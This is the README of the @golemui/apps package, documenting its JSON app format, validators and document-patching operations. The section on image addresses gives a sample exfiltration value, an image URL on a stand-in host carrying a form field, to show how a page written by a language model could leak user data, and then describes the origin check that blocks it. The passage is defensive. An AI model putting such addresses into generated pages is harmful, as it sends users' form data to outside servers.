# @golemui/apps

[GolemUI](https://golemui.com): dynamic forms from JSON for React, Angular, Vue, Lit and vanilla JS.

The format of a GolemUI app document: an app with its pages, dialogs, data sources and handlers as one JSON object. The package has the TypeScript types of the document, a decoder that checks a JSON value against the format, the JSON Schema of the format, and the types of a widget catalog. The entry `@golemui/apps/validator` has two validators: `validatePageBody` checks the widgets of one page against a catalog, and `validateAppDocument` checks a whole document. The entry `@golemui/apps/operations` has `applyOperations`, which changes a document with a batch of operations: the ones of JSON Patch, and three that change a widget by its name. The entry `@golemui/apps/runtime` runs one page body as a form with `createPageRuntime`, and an app document with `createAppRuntime`. The entry `@golemui/apps/agent` writes the format, the issues and the data of an app as text for a language model.

## Install

```bash
npm install @golemui/apps
```

npm and pnpm also install the peer dependencies of this package. Yarn does not, so name them:

```bash
yarn add @golemui/apps @golemui/core rxjs
```

## Usage

`decodeAppDocument` checks a parsed JSON value. It returns the typed document, or the issues of the value. Each issue has a code, a message and the JSON Pointer of the wrong value.

```ts
import { decodeAppDocument } from '@golemui/apps';

const result = decodeAppDocument(JSON.parse(text));

if (result.ok) {
  console.log(Object.keys(result.value.pages));
} else {
  for (const issue of result.issues) {
    console.log(`${issue.code} at "${issue.path}": ${issue.message}`);
  }
}
```

The decoder checks the structure of the document. It evaluates no expression, and it does not check that a reference such as `pages.home` names an entry that exists.

The list `issues` holds the first 100 issues that the decoder finds. The decoder also adds no issue to a list whose paths and messages already hold 1,000,000 characters (UTF-16 code units). A list that is not complete ends with an issue of the code `TOO_MANY_ISSUES`. Its message has the number of the issues that the decoder found.

The decoder accepts a value with at most 1,000,000 items of arrays and keys of objects, and with at most 100 levels of nesting. A value above one of these limits is an issue. An object or an array that the value holds at several places counts at each place. No limit holds for the length of a text, so a host that reads the JSON text of other people limits the size of that text.

A document has the key `formatVersion`. `upgradeAppDocument` brings a document of an older format version to the newest one. Call it before the decoder for a document that can be old.

The JSON Schema of the format is the raw file `@golemui/apps/schemas/app.schema.json`.

## The widget catalog

A catalog lists the widget types that an app can use. Three types describe it:

- `AppCatalog` maps each widget type to its entry.
- `AppCatalogEntry` is the entry of one widget type: its `kind`, the `events` that the widget sends, the shape of each prop in `props`, the `required` props, the props that another prop needs in `dependentRequired`, and the named shapes in `$defs`. An entry with no `props` says nothing about the props of its type. The entry of an input can also have `defaultValue`, the shape of its first value, and `dateTime`, which says that the value is a date with a time and no time zone: one text (`value`), an object with `start` and `end` (`range`), or a list of such objects (`ranges`). `sensitive: true` in the entry of an input says that its value is secret, such as a password, see [Secret values](#secret-values). The entry of a layout can also have `minChildren` and `maxChildren`, the limits for the number of its children. An entry with none of these keys says nothing about them.
- `AppPropShape` is the shape of a value that a document writes: the value of a prop, or the first value of an input. It uses keywords of JSON Schema, each with its meaning of draft 2020-12: `type`, `enum`, `const`, `anyOf`, `$ref`, `minLength`, `maxLength`, `pattern`, `minimum`, `maximum`, `exclusiveMinimum`, `exclusiveMaximum`, `items`, `minItems`, `maxItems`, `properties`, `required`, `additionalProperties`, `minProperties`, `maxProperties` and `format`. The `format` `image-url` marks a text as the address of an image, and `link-url` marks it as the address of a link, see [Addresses](#addresses). A format stands on the shape of the text itself, which has the `type` `string` and no `array` and no `object` beside it. A list of images has it in `items`. JSON Schema does not have these formats, so a host that also reads the shapes with Ajv adds the option `formats: { 'image-url': true, 'link-url': true }`. A shape has no other keyword. A `$ref` names a shape in `$defs` of the same entry, so a shape can contain itself.

Two rules hold for every prop, and an entry does not repeat them. A text that is exactly one `{{ }}` can stand in place of the value. A key with a state suffix, such as `zoom.compact`, has the shape of `zoom`. The prop `template` of a `repeater` follows neither rule, because its value is always a layout widget.

A widget set gives the catalog of its widgets. The catalog of the GolemUI widgets is `guiCatalog` of `@golemui/gui-shared/catalog`. A host adds an entry for each of its own widget types:

```ts
import type { AppCatalog } from '@golemui/apps';
import { guiCatalog } from '@golemui/gui-shared/catalog';

const catalog: AppCatalog = {
  ...guiCatalog,
  'acme-mapPicker': {
    kind: 'input',
    events: ['load', 'change', 'blur'],
    props: {
      zoom: { type: 'integer', minimum: 1, maximum: 20 },
      mode: { enum: ['road', 'satellite'] },
    },
    required: ['zoom'],
    defaultValue: { type: 'string', minLength: 1 },
  },
  'acme-photo': {
    kind: 'display',
    events: [],
    props: { src: { type: 'string', format: 'image-url' } },
  },
  'acme-split': { kind: 'layout', events: [], minChildren: 2, maxChildren: 2 },
};
```

## The validator of a page

`validatePageBody` of the entry `@golemui/apps/validator` checks the states and the widgets of one page against a catalog. Its input is a parsed JSON value with the key `body` and the optional key `states`.

```ts
import { validatePageBody } from '@golemui/apps/validator';
import { guiCatalog } from '@golemui/gui-shared/catalog';

const result = validatePageBody(
  {
    states: { business: "$form.type === 'business'" },
    body: [
      { kind: 'input', type: 'textinput', path: 'vat', 'label.business': 'Company VAT' },
      { kind: 'action', type: 'button', label: 'Save', on: { click: 'saveStarted' } },
    ],
  },
  { catalog: guiCatalog, hostEvents: { saveStarted: {} } },
);
```

The result has the form of the result of the decoder, and its list of issues has the same limits. The function first checks the form of the page body with the rules of the decoder. A page body with a wrong form gets the issues of its form, and no other rule runs. Then these rules run:

- The `type` of a widget is a type of the catalog (`UNKNOWN_WIDGET_TYPE`), and its `kind` is the kind of its catalog entry.
- A key of `props` is a prop of the entry, its value fits the shape of the prop, and each prop that the entry needs is there. A text that is exactly one `{{ }}` passes for every shape.
- The `defaultValue` of an input fits the shape `defaultValue` of the entry, also inside a list or an object. `null` is a value like each other one, and most inputs refuse it. An input with no first value has no key `defaultValue`.
- A layout with children has at least `minChildren` and at most `maxChildren` of them. An empty `children` always passes. Each written child counts, also one that `include` or `exclude` hides.
- A `uid` has only the characters A-Z, a-z, 0-9, `_` and `-`, with a letter first, and it is not the name of a member of every JavaScript object, such as `toString`. The name of a widget is its `uid`, and the name of an input with no `uid` is its `path`. Two widgets of a page cannot have one name (`DUPLICATE_NAME`).
- The name of a state is one or more names of the form of a uid, joined by `:`, such as `register:adult`. A state in the suffix of a key (`label.business`), in `include.in` or in `exclude.from` is a state of `states` (`UNKNOWN_STATE`).
- A key of `on` is an event of the entry, with or without a state suffix (`UNKNOWN_EVENT`). Its value holds no `{{ }}`.
- The `path` of an input is a list of keys joined by single dots, such as `address.city`. It holds no `{{ }}` and no key `__proto__`, `constructor` or `prototype`. The path of an input in the row of a repeater is the path of the row or a path below it: `lines.items` or `lines.items.amount` for the repeater with the path `lines`. Some paths cannot be the name of a widget: the name of a member of every JavaScript object, a path that ends with an index such as `[0]`, and a path such as `#0.1`, which is a name that a form gives to a widget with no name. An input with such a path needs a `uid`.

The function also checks each expression of the page body. It does not evaluate one.

- An expression stands where a form evaluates one: a `{{ }}` in a `label` and in a text of `props`, a `validator` that is one `{{ }}`, a first-level value of a validator object that is exactly one `{{ }}`, and a param of a translation that starts with a scope root, such as `$form.name`. The `when` of `include`, `exclude`, `disabled` and `readonly`, and a value of `states`, are each one whole expression with no braces.
- An expression passes the strict check of a form (`INVALID_EXPRESSION`): it parses, it only reads, and it has at most 400 characters, 80 nodes and a depth of 30. A `{{` has a `}}` after it, and no `{{ }}` is empty. Text that the compiler of a form refuses, such as `()`, gets the same issue. So does an expression with nothing after a `;` or after the `:` of a condition, such as `$form.vip ? 'VIP' :`, because the empty part is always `undefined`.
- A `when` and a value of `states` can give `true` or `false`. A written text or number, a list, an object and arithmetic never give one, so they get `INVALID_EXPRESSION`.
- A form reads the expression of a state in parentheses, and it joins a state such as `register:adult` with the state `register` as `(...) && (...)`. That text passes the same check. So a state has at most 398 characters, it does not end inside a comment, and the joined text of a child state has at most 400 characters, 80 nodes and a depth of 30. A chain of states gets at most one issue about its joined text, at the first state that a form refuses.
- In the row template of a repeater, a form writes the index of the row into a `when`, as in `$form.lines[0].qty` for `$form.lines.items.qty`. That text passes the same check, and each index adds one node to it.
- A text that a form does not evaluate holds no `{{` (`INVALID_VALUE`): a text inside a list or an object of a prop, a `defaultValue`, a value of a validator that is not exactly one `{{ }}`, and the `key` and a param with braces of a translation.
- A form gives the `default` of a translation unchanged to the translator of the host. So this text can hold a placeholder of the translator, such as `Hello {{name}}`. A `{{ }}` with a name that starts with `$`, such as `{{ $form.name }}`, is an issue there (`INVALID_VALUE`).
- A name of an expression starts with `$`, or it is a parameter of an arrow function. A name such as `form` or `Math` does not exist (`ROOT_NOT_ALLOWED`). `$item` and `$index` stand only in the row template of a repeater.

The function does not check the shape of a `defaultValue` or the number of `children` when the entry has no key for it. It does not compare the `defaultValue` of a repeater with the inputs of its row.

A fault of an option makes the function throw a `TypeError` whose message lists the faults. Examples are a shape of the catalog with an unknown keyword, and a name in `allowedWidgets` that is no type of the catalog. A key of the options with another name is also a fault, so a typing mistake such as `allowedWidget` gets a message. The options:

- `catalog` is required. The function checks a catalog object at its first use, and it keeps a copy of a catalog that passed. So a change of the object after its first use has no effect.
- `allowedWidgets` lists the widget types that the page can use. A type of the catalog outside the list gives `WIDGET_TYPE_NOT_ALLOWED`. With no list, the page can use every type of the catalog.
- `hostEvents` lists the events of the host, such as `{ saveStarted: {}, countriesNeeded: { events: ['load'] } }`. A value of `on` is then one of these names (`UNKNOWN_HOST_EVENT`). A page body has no handlers, so a reference such as `handlers.save` is an unknown host event. A host event with a list `events` handles only those widget events, and a host event with no list handles every widget event except `load` (`HOST_EVENT_NOT_ALLOWED`). With no `hostEvents`, the function checks no name of a host event, and it reports each `load` key. An item of `events` is the name of an event of a catalog entry, with no state suffix: a host event that lists `click` also handles `click.busy`. The optional key `description` says in one sentence what the event does, for the author of a page.
- `validators` lists the validator types of the host, such as `{ string: { regularExpressions: ['pattern'] }, number: {}, custom: { rules: ['required', 'vat'] } }`. The `type` of a validator of an input is then one of these names (`UNKNOWN_VALIDATOR`). A type with a list `rules` takes only those keys beside `type`, so the list has every key that the type can have, also `required`. The list `regularExpressions` of a type names the rules whose text is a JavaScript regular expression, such as `pattern` of the validators of `@golemui/gui-validators`. The function compiles such a text as `new RegExp(text)`, with no flag, and a wrong one, such as `[a-`, gives `INVALID_VALUE`. A value that is no text gives `INVALID_TYPE`, and `null` is no rule. The function does not compile a text with a `{{ }}`. The message has the reason in the words of the JavaScript engine that runs the function. An older browser can refuse a text that the server accepted, so in a running app the issue is a warning for `onIssue`: the app starts, and only this input shows an error. A batch of an agent that changes the document is refused while the new document has such a wrong rule. With no such list, a page with a wrong text passes, and a user who fills in the input reads "This field cannot be validated". Each name of `regularExpressions` is also in `rules`, when the type has that list. The function compares no other value of a rule, so it does not check a validator inside another validator. With no `validators`, the function checks no name of a type and of a rule. It checks the expressions of a validator in each case.
- `functions` lists the functions of the host, such as `{ today: {}, sumOf: { args: [{ name: 'lines', schema: { type: 'array' } }] } }`. A read of `$fn` is then one of these names (`UNKNOWN_FUNCTION`). For a function with `args`, a call gives the args in their order: no arg is missing unless it has `optional: true`, and no arg is too many. An arg that the expression writes out, such as `1` or `'EUR'`, has the type of its `schema`, with the keywords that the option `requests` of `validateAppDocument` reads. The function does not check an arg that the expression reads or computes. An arg after an optional arg is optional too. With no `functions`, the function checks no read of `$fn`. The optional key `description` says what a function gives, for the author of a page.
- `imageOrigins` lists the origins from which images can load, such as `['https://cdn.example.com', 'http://localhost:4200']`. An origin is the scheme, the server and a port that is not the default one, with no path and no wildcard. The next section has the rules. With no `imageOrigins`, the function checks no address of an image.
- `scopeRoots` lists the names of the scope roots that the host gives to the page, each with no `$`, such as `['meta']`. An expression then reads only the roots of a form (`$form`, `$errors`, `$formIsInvalid`, `$fn`, `$log`, and `$item` and `$index` in a row template) and `$<name>` for each name of the list (`ROOT_NOT_ALLOWED`). So an expression with `$meta` needs `scopeRoots: ['meta']`. A name that each form has, such as `form`, is a fault of the list. With no `scopeRoots`, the function checks no name that starts with `$`, except `$item` and `$index` outside a row template.

### The addresses of images

A browser sends a request to the server of each image. So a page from a source that the host does not trust, such as a language model, can send data to another server in the address of an image: `https://a.example.com/x.png?name={{ $form.name }}`. With the option `imageOrigins`, the function checks each text that the catalog marks with `format: 'image-url'` (`ORIGIN_NOT_ALLOWED`):

- An address with a server needs an origin of the list. An address such as `//cdn.example.com/photo.png` has no scheme, and it needs its server in the list with `https` or with `http`. An address that writes out the server of the page itself also needs that origin in the list.
- An address with no scheme and no server, such as `/photo.png`, passes. It loads from the page itself.
- A `data:` address of an image passes, because it sends no request. A `data:` address of another type and each other scheme, such as `blob:`, do not pass.
- An empty list allows no origin, so each address with a server gets an issue, also `https://{{ $form.host }}/photo.png`.

The function does not know the result of an expression. It checks the text before the first `{{`, and it gives an issue only when no result of the expression can make the address right. So `{{ $form.photo }}` passes. `https://{{ $form.host }}/photo.png` and `https://cdn.example.com{{ $form.path }}` pass when the list has an origin with `https`.

The function does not check these addresses:

- An image inside a Markdown text, and the `href` of a link.
- An address in the data of the form, such as in the `defaultValue` of a repeater or of an input around the image, in a step `formData` and in the `data` of a page and of a step `openDialog`.
- An address that a step `formProp` sets for a widget after the first 100 pages and dialogs that run the handler.

A running page also checks each image address that an expression computes for a prop. It still checks no image inside a Markdown text and no link, see [Page bodies of other authors](#page-bodies-of-other-authors). The list finds mistakes in a page, and it does not replace the protection of the browser. A host that shows pages from a source that it does not trust also sets the directive `img-src` of its Content Security Policy to `'self'`, `data:` and the same origins.

## The validator of a document

`validateAppDocument` of the same entry checks a whole app document. Its input is a parsed JSON value. Its options are the options of `validatePageBody` except `scopeRoots`, and the requests of the host.

```ts
import { validateAppDocument } from '@golemui/apps/validator';
import { guiCatalog } from '@golemui/gui-shared/catalog';

const result = validateAppDocument(JSON.parse(text), {
  catalog: guiCatalog,
  hostEvents: { exportStarted: { events: ['click'] }, customerSaved: { events: [] } },
  validators: {
    string: { regularExpressions: ['pattern'] },
    number: {},
    custom: { rules: ['required', 'vat'] },
  },
  requests: {
    'customers.list': { readOnly: true },
    'customers.get': {
      readOnly: true,
      args: { type: 'object', properties: { id: { type: 'string' } }, required: ['id'] },
      result: {
        type: 'object',
        properties: { id: { type: 'string' }, company: { type: 'string' } },
      },
    },
  },
});

if (!result.ok) {
  console.log(result.issues.map((issue) => `${issue.path}: ${issue.message}`));
}
```

The function first checks the form of the document, as `decodeAppDocument` does. A document with a wrong form gets the issues of its form, and no other rule runs. Then the rules of a page run for each page and each dialog, and these rules run for the document:

- An id of a page, a dialog, a source, a handler or a step, and a key of `app`, has only the characters A-Z, a-z, 0-9 and `_`, with a letter first. It is not `prototype`, and not the name of a member of every JavaScript object. A page and a dialog cannot have one id.
- A value of `app` holds no `{{`, at each depth (`INVALID_VALUE`). The values are data, and nothing evaluates them. A step `set` writes a computed value.
- A reference such as `pages.customer` names an entry of the document (`UNKNOWN_PAGE`, `UNKNOWN_DIALOG`, `UNKNOWN_SOURCE`, `UNKNOWN_HANDLER`) or a request of the host (`UNKNOWN_REQUEST`). It holds no `{{ }}`.
- A value of `on` of a widget that starts with `handlers.` names a handler of the document. Every other value is the name of a host event. So only a step `emit` can send a host event whose name starts with `handlers.`. A handler cannot handle the widget event `load` (`HANDLER_NOT_ALLOWED`).
- The `path` of a page starts with `/`, and its parts are joined by one `/`. A part is a text of letters and digits of every language, `-`, `_`, `.` and `~`, or a param such as `:id`. The name of a param has the form of an id. No part has a character with no visible form, such as U+200B. Two pages cannot have paths that match the same addresses, such as `/customers/:id` and `/customers/:key` (`DUPLICATE_ROUTE`). The path of the `start` page has no param.
- The `data` of a page has the first values of its inputs: an object, or a text that is exactly one `{{ }}` and gives an object. A page with a `draft` has no `data`, because the source of the draft fills the page (`INVALID_VALUE`). Both are rules of the form, so `decodeAppDocument` checks them too. The first values of a dialog stand in the `data` of the step `openDialog`. The function does not compare the keys of `data` with the inputs, for a page and for a dialog.
- The `params` of a step `navigate` are the params of the path of its page.
- The args of a source and of a step `request` fit the schema of the request: the name of each arg, each arg that the request needs, and the type of each value that the document writes out. A text that is exactly one `{{ }}` passes for every type.
- The request of a source changes nothing (`REQUEST_NOT_READ_ONLY`), see [the declaration of a request](#the-declaration-of-a-request).
- A list `pick` of a source has one key or more. No key has a dot or a `{{ }}`, and no key is `__proto__`, `constructor` or `prototype`. A source with `ssr: true` is one that a page loads when it opens.
- The `path` of a step `set` names a key that `app` declares, or a place below one (`UNKNOWN_APP_KEY`). The `path` of a step `formData` and each key of `issues` of a step `formErrors` are keys joined by single dots. None of these paths holds a `{{ }}` or has a key `__proto__`, `constructor` or `prototype`.
- The `uid` of a step `formProp` is the name of a widget of each page and each dialog that runs the handler (`UNKNOWN_WIDGET`). For a step with `when`, one page or dialog with that widget is enough. The function compares the first 100 pages and dialogs. The `prop` is the name of a prop with no state suffix. The `uid` and the `prop` hold no `{{ }}`. The `prop` is a prop of the type of that widget in the catalog (`UNKNOWN_KEY`), and a `value` that the document writes out fits the shape of the prop. A `value` that is exactly one `{{ }}`, and a list or an object that holds a `{{ }}`, pass for every shape. A text with a `{{ }}` and other characters, such as `{{ $event.data.hour }}:00`, passes for each shape that allows a text. With `imageOrigins`, each address of an image in the `value` follows the rules of a page (`ORIGIN_NOT_ALLOWED`) for each widget with that name, also when the step has a `when`. A step cannot set the prop `template` of a repeater, also with a `when`.
- The `name` of a step `emit` is a host event (`UNKNOWN_HOST_EVENT`). It holds no `{{ }}`.

The function checks the expressions of the whole document with the rules of a page. A document says which names each place reads, so a name that starts with `$` is one of these (`ROOT_NOT_ALLOWED`):

| Place                               | Names                                                                                                                                                       |
| ----------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------- |
| The body and the states of a page   | `$form`, `$errors`, `$formIsInvalid`, `$fn`, `$log`, `$sources`, `$route`, `$app`, `$handlers`, and `$item` and `$index` in a row template                  |
| The body and the states of a dialog | The names of the body of a page, and `$dialog`                                                                                                              |
| The `title` of a page               | `$sources`, `$route`, `$app`, `$handlers`, `$fn`                                                                                                            |
| The `title` of a dialog             | The names of the title of a page, and `$dialog`                                                                                                             |
| The `data` of a page                | `$route`, `$app`, `$fn`                                                                                                                                     |
| The `args` of a source              | `$route`, `$app`, `$fn`                                                                                                                                     |
| A step of a handler                 | `$sources`, `$route`, `$app`, `$handlers`, `$event`, `$results`, `$fn`, `$log`, `$error` in a list `onError`, and `$dialog` in a handler that a dialog runs |

A `title`, the `data` of a page, the `args` of a source, and these keys of a step hold texts with `{{ }}`, at each depth: `params` and `query` of `navigate`, `args` of `request`, `value` of `set`, `formData` and `formProp`, `issues` of `formErrors`, `text` of `toast`, `context` and `data` of `openDialog`, `result` of `closeDialog`, and `context` of `emit`. The `when` of a step is one whole expression that can give `true` or `false`. A handler reads the data of the form as `$event.data`.

The function reports a read that is always `undefined`. Only a key that the expression writes out counts, as in `$app.total` and `$app['total']`:

- `$app.<key>` names a key that `app` declares (`UNKNOWN_APP_KEY`), and `$handlers.<id>` names a handler (`UNKNOWN_HANDLER`).
- `$sources.<id>` names a source that the page or dialog of the expression lists in `uses` or names in `draft.from` (`UNKNOWN_SOURCE`). For a step, each page and each dialog that runs the handler lists the source. For a step with `when`, or below one, one such page or dialog is enough. The function compares the first 100 pages and dialogs.
- `$sources.<id>.data.<key>` names a key that the `pick` of the source keeps (`UNKNOWN_KEY`). The function skips an index, so `data[0].name` needs `name` in the `pick`. `data.length` and a call such as `data.map(...)` pass.
- `$results.<id>` names a step that stands before the step in its handler (`UNKNOWN_KEY`). A step of a list `onError` counts only for the steps of that list and of the lists inside it.
- `$route.params.<name>` in a page names a param of the path of the page (`UNKNOWN_KEY`).
- `$event.<key>` is `data`, `detail`, `row` or `widget`. `$event.row` has `index`, `indexes` and `path`, and `$event.widget` has `uid`, `type` and `path` (`UNKNOWN_KEY`).

The function also reports a read of a key that the declared answer of a request does not have (`UNKNOWN_ANSWER_KEY`). The section [The answer of a request](#the-answer-of-a-request) has the rules.

A submit button on a page with no `on.submit` gets the issue `SUBMIT_NOT_HANDLED` with `severity: 'warning'`. A dialog has no `on.submit`, so a submit button of a dialog gets this warning when its `on` has no event other than `load`. A document with warnings and no error has `ok: true`, and its warnings are in `issues`. With errors, the warnings come after the errors. The issue `TOO_MANY_ISSUES` is always the last one.

### The declaration of a request

The option `requests` lists the requests of the host. A key is the id of a request, as in `requests.customers.get`. One object with these keys fits `validateAppDocument`, `applyOperations` and `createAppRuntime`. Its type is `AppRequestDeclaration` of the entry `@golemui/apps`. A wrong form of a key and an unknown key make each of these functions throw a `TypeError`. So does a request with `readOnly: true` that also has `userGesture: true` or an id in `invalidates`. A request can be an object of a class with one of these keys. Then an unknown key of it is no fault.

| Key of a request     | What it says                                                                                                                                                                                                       |
| -------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| `description`        | What the request does, in one sentence for the author of a document. `describeAppFormat` gives it to a language model. No function checks a document with it.                                                      |
| `args`               | The JSON Schema of the args. The validator checks the written args of a source and of a step. A running app checks the computed args before it calls `run`.                                                        |
| `result`             | The JSON Schema of the answer. The validator checks the reads of the answer, see [the next section](#the-answer-of-a-request).                                                                                     |
| `readOnly`           | `true` says that the request changes nothing.                                                                                                                                                                      |
| `userGesture`        | `true` allows the request only after a click or a submit of the user.                                                                                                                                              |
| `callers`            | Who can cause a call with a step. The default is `['user']`, so a load that a change of an agent causes has the caller `agent`. A click on a button of an agent has the caller `user`. Only a running app uses it. |
| `invalidates`        | The ids of the requests whose data is out of date after a success of this one.                                                                                                                                     |
| `run(args, context)` | Gives the answer as JSON, or a promise of it. Only a running app needs it and calls it. The app works with a copy of the answer. `context.signal` is aborted when nobody needs the answer any more.                |

- **`args`** can be the input schema of a tool or the result of `z.toJSONSchema(type, { io: 'input' })`. The validator checks the rules of the keywords `type`, `enum`, `properties`, `required`, `items` and `additionalProperties`, and of `nullable` from OpenAPI 3.0. It checks no rule of another keyword. An arg is a key of `properties` or a name in `required`, unless `additionalProperties` is `true` or a schema, or another keyword can declare more args, such as `allOf`.
- **The request of a source** must change nothing, because a source loads with no action of the user. When one request of the list has the key `readOnly` or `run`, a source can use only a request with `readOnly: true`. In a list with neither key, a source can use each request with no `userGesture: true` and with no id in `invalidates`. Each other request of a source is an issue with the code `REQUEST_NOT_READ_ONLY`.
- With no `requests`, the validator compares no id, no args and no read with a request. A reference to a request still holds no `{{ }}`, and the function still checks the expressions of the args.

### The answer of a request

The key `result` of a request is the JSON Schema of the value that `run` returns. **`properties` lists all keys of an object, also with no `"additionalProperties": false`.** A read of another key is an error with the code `UNKNOWN_ANSWER_KEY`. A host that does not know all keys of an object writes `"additionalProperties": true` into its schema.

```ts
const requests = {
  'customers.get': {
    readOnly: true,
    result: {
      type: 'object',
      properties: {
        id: { type: 'string' },
        company: { type: 'string' },
        // The host does not know all keys of this object.
        labels: { type: 'object', properties: {}, additionalProperties: true },
      },
    },
  },
};
// Unknown key "companyName" of the data of source "customer" in the expression
// "$sources.customer.data.companyName" in "title" of page "customer": the result of request
// "customers.get" declares no such key. Declared keys: "id", "company", "labels".
```

The function checks each key that an expression writes out after `$sources.<id>.data` and after `$results.<id>` of a step `request`, at each depth. It also checks each item of the `pick` of a source.

- An answer that is a list has `length`, an index such as `data[0]` and the methods of a list. A text has `length`, an index and the methods of a text. A number has the methods of a number. The name of a method with no call, such as `data.map`, is an unknown key.
- `type: ['object', 'null']`, `nullable: true` and an `anyOf` or `oneOf` with one schema and `{ "type": "null" }` count as the schema with no `null`.
- **A place that the function cannot decide gives no issue**, and so do the keys below it: a schema with no `type` and no `properties`, an object schema that names no key and has no `additionalProperties`, a key that only `required` names, a `type` with two names, and a schema with another keyword that can declare keys, such as `$ref`, `allOf`, an `anyOf` with two objects or `patternProperties`. So replace each `$ref` with its schema before you give `result` to the function.
- An id that two steps before the read have gives no issue.

The function does not find these wrong names of a key, so test a page with a real answer too:

- the `key` of a column of a table, and each other text of a prop that names a key
- a key of the parameter of a callback, as in `data.find((row) => row.idd === 1)`, and a key after a call or after a computed key
- a key after `??`, `||` or a condition, as in `($sources.customer.data ?? {}).companyName`
- a call of a method that only another type has, such as `toUpperCase()` on a number
- `$item` in a row of a repeater, `$event.detail.row` of a click on a table, and `$form` of a page with a `draft`

**When to call the validator.** Call it when you store a document, and again when you change the answer of a request, because a stored document can read a key that is gone. To remove a key of an answer:

1. Call `validateAppDocument` with the new `result` for each stored document.
2. Correct each document that has an issue.
3. Change the server.

**In a running app.** An app with a wrong read starts, and after `start()` the callback `onIssue` gets the issue as a warning. The read gives `undefined`: a text with only this read is empty, `{{ 'Company: ' + $sources.customer.data.companyName }}` shows `Company: undefined`, and a step `request` sends no such arg. A batch of an agent that changes the document is refused while the new document has such a read, also when the read was there before the batch. The same batch can correct it. A batch with only `setApp` changes no document, so it applies. The app does not compare a real answer with `result`.

## The operations

`applyOperations` of the entry `@golemui/apps/operations` changes a document with a batch of operations. It is for a tool or a language model that changes a part of an app and does not write the whole document again. Its input is a document, a list of operations that nobody checked, and the options of `validateAppDocument`.

```ts
import { applyOperations } from '@golemui/apps/operations';

const result = applyOperations(
  document,
  [
    { op: 'test', path: '/pages/customer/title', value: 'Customer' },
    { op: 'replace', path: '/pages/customer/title', value: 'Client' },
    { op: 'add', path: '/sources/orders', value: { request: 'requests.orders.list' } },
    { op: 'setProps', page: 'pages.customer', uid: 'orders', props: { pageSize: 20 } },
  ],
  { catalog, requests, hostEvents, functions, validators, imageOrigins },
);

if (result.ok) {
  save(result.value);
  console.log(result.changes);
} else {
  console.log(result.issues.map((issue) => `${issue.path}: ${issue.message}`));
}
```

All operations of a batch apply, or none does. The function first checks the form of every operation. Then it applies them in their order, and the first operation that cannot apply ends the batch. Between two operations the document can be invalid. At the end, the rules of `validateAppDocument` run on the whole document, and an error refuses the batch. So a document that had an error before the batch needs an operation that corrects it. A warning does not refuse the batch.

### The operations of JSON Patch

Six operations are the ones of JSON Patch (RFC 6902): `add`, `replace`, `remove`, `move`, `copy` and `test`. `path` and `from` are JSON Pointers with the ids of the document, such as `/handlers/save/0/text`. A `test` ignores the order of the keys. A `replace` with only another order of the keys changes the document, because the order of `states` has a meaning. The function has three differences from the RFC:

- An unknown key of an operation is an error. The RFC ignores it.
- An `add` at a key that exists is an error (`EXISTING_PATH`), and so is such a target of a `move` or a `copy`. Use `replace` to change a value. The RFC replaces the value, and then an operation can remove a page that its author did not know. In one case, an `add`, a `move` and a `copy` replace the value here too: a page whose `body` is an empty list, such as the start page of a new app. A `move` of a value to its own place is accepted and changes nothing.
- Some paths are never written (`FORBIDDEN_PATH`), and they cannot be the `from` of a `move` or a `copy`. A `test` reads each of them except the last kind:
  - The whole document, `/$schema` and `/formatVersion`.
  - A place below the `body` of a page or a dialog, such as `/pages/customer/body/0`, because a wrong position changes another widget. The operations on widgets change one widget, and a `replace` can write the whole `body`.
  - A path with a part `__proto__`, `constructor` or `prototype`.

### The operations on widgets

Three operations change a widget of a page or of a dialog by its name. The name is the `uid` of the widget, or the `path` of an input with no `uid`. The operation has the key `page` or the key `dialog`, with a reference such as `pages.customer` or `dialogs.confirm`.

```ts
const operations = [
  // Puts a new widget into the layout `buttons`, after the button `save`.
  {
    op: 'upsertWidget',
    page: 'pages.customer',
    widget: { kind: 'action', type: 'button', uid: 'cancel', label: 'Cancel' },
    parent: 'buttons',
    after: 'save',
  },
  // Writes the prop `hint` of the input `email`, and removes its prop `icon`.
  { op: 'setProps', page: 'pages.customer', uid: 'email', props: { hint: 'Work', icon: null } },
  // Removes a widget with every widget inside it.
  { op: 'removeWidget', dialog: 'dialogs.confirm', uid: 'help' },
];
```

`upsertWidget` replaces the widget with the same name at its place, or puts a new widget into the page:

- `after` and `before` name the widget beside it. `parent` names the layout around it. With `parent` alone, a new widget and a widget from another place go to the end of its children, and a child of `parent` stays where it is. An operation has `after` or `before`, and not both. With `parent` beside one of them, the named widget is a child of `parent`. A new widget with none of these keys goes to the end of the `body`.
- A widget that the page has moves only when the operation names another position. A position where the widget is already moves nothing. A move takes everything inside the widget along. The operation has the whole widget also for a move.
- **The operation removes each key that it does not send**, such as `label`, `on`, `include` and each prop. It keeps two things: the `children` of a layout when the operation has no `children`, and the row template of a repeater when it has no `props.template`. This holds for the widget of the operation, and not for a layout inside it.
- `children: []` removes the children. A new layout needs the key `children`, so a mistake in the name of a layout makes no empty layout.
- A layout with children and a repeater cannot become a widget that has no place for the widgets inside it.
- No widget inside the operation can have the name of a widget outside the widget that the operation replaces. Move that widget with its own `upsertWidget`.
- An `upsertWidget` finds the old widget only by its name. An input with a new, a changed or a missing `uid` is a new input, and so is an input with no `uid` and another `path`. The old input stays, so also send a `removeWidget` for it. For a repeater, send it first when the new one has the same row.
- A repeater with another `path` also needs new paths for the inputs in its row.

`setProps` writes the given props and keeps the other ones. It writes no other key of the widget. `null` removes a prop that the widget has. A `null` for another prop refuses the batch (`UNKNOWN_PATH`). An empty `props` stays.

The row template of a repeater can be changed and replaced. It can be a `parent`, and it cannot be removed or moved.

Each display, action and layout widget that a batch brings needs a `uid` (`MISSING_KEY`), also a child, a row template, and a widget in a new page or a new `body`. A later operation can then name it. A widget with no name that the document had before is no error, also after a `move` or a `copy` of its page.

An operation does not guess the widget that it names. An unknown name in a `removeWidget`, a `setProps`, `after`, `before` or `parent` (`UNKNOWN_WIDGET`), a name that two widgets have (`DUPLICATE_NAME`) and a wrong position (`INVALID_POSITION`) refuse the batch. An `upsertWidget` whose widget has an unknown name adds a new widget.

`nameWidgets` of the same entry gives a name to each display, action and layout widget that has none, so that operations can name every widget of an older document. The new names are `heading_1`, `button_1` and so on. The function returns a new document and does not change its argument. When every widget has a name, it returns its argument.

```ts
import { nameWidgets } from '@golemui/apps/operations';

const namedDocument = nameWidgets(document);
```

### The result

With `ok: true`, `value` is the new document. It shares every part that no operation wrote with the old document. When no operation changed anything, for example with only `test` operations, `value` is the old document itself. The function never changes its arguments.

